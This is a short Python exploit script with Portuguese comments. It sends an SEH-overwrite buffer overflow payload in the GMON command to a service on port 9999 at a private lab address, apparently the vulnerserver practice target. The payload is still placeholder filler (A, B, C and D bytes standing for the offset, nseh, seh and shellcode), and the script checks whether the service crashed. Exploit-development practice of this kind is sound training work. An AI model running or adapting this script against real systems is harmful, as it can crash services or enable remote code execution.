import socket
import time

target = "192.168.0.15"
port = 9999

#Vou trabalhar em payload te 10k
offset = b"A" * 3514 #Ajuste para o nseh
seh = b"B" * 4
nseh = b"C" * 4
shellcode = b"D" * (6474  - len(offset) - len(nseh) - len(seh))

payload = offset + nseh + seh + shellcode

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(5)
s.connect((target, port))

banner = s.recv(1024)
if not banner:
	print("[!] Sem banner. Serviço pode ter crashado.")

s.send(b"GMON /.:/ " + payload + b"\r\n")
response = s.recv(1024)

if not response:
	print("[!] Sem resposta no GMON. Possível crash.")

s.close()

